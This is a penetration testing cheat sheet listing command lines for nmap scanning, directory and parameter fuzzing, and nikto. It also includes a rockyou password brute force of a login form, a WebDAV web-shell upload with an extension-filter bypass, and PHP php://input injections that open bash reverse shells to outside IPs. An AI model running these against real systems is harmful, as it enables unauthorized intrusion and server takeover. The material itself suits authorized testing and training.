# Welcome to the Penetration Testing CheatSheet

***

## GENERAL



#### * Nmap Scanning

***

##### Fast results with version:

nmap -sV --max-retries 1 --min-rate 5000 target -p-

##### Fast results with version and run default vuln scripts:

nmap -sV -sC --max-retries 1 --min-rate 5000 target -p-

#### * Directory Traversal

***

##### GoBuster Basic
 
gobuster -u http://target -w /usr/share/wordlists/dirb/big.txt -t 200

##### GoBuster No Certificate Check, SSL 

gobuster -u https://target -w /usr/share/wordlists/dirb/big.txt -t 200 -k

##### WFUZZ Basic

wfuzz -c -z file,/usr/share/wordlists/wfuzz/general/big.txt --hc 404,403 -u http://target/FUZZ

##### ffuf Basic 

ffuf -w /usr/share/wordlists/dirb/big.txt -u https://target/FUZZ

##### ffuf Get Fuzzing

ffuf -w /path/to/paramnames.txt -u https://target/script.php?FUZZ=test_value -fs 4242

##### ffuf Password POST request Fuzzing , ignore results that are 401 error code

ffuf -w /usr/share/wordlists/rockyou.txt -X POST -d "username=admin\&password=FUZZ" https://target/login.php -fc 401

#### * Web Tools

***

##### Nikto Basic

nikto -h http://target

##### Cadaver Basic ( WebDav Client ) 

cadaver target

##### Cadaver Basic upload ( WebDav Client ) 

1. cadaver target 
2. put local_path_to_file eg . put /root/Desktop/shell.asp
3. if .asp is not allowed to be uploaded, try .txt and then type cp shell.txt shell.asp OR cp shell.txt shell.asp;.txt

##### Kadimus ( when using php://input ) 

./kadimus -u https://target/section.php?page=php://input%00 -C \ '<?php echo shell_exec("bash -i >& /dev/tcp/1.1.1.1/4444 0>&1 2>&1"); ?>' -T input

##### Curl ( when using php://input )

curl -s --data "<? echo shell_exec('bash -i >& /dev/tcp/10.1.1.1/443 0>&1');?>" "http://target/admin.php?path=php://input%00"



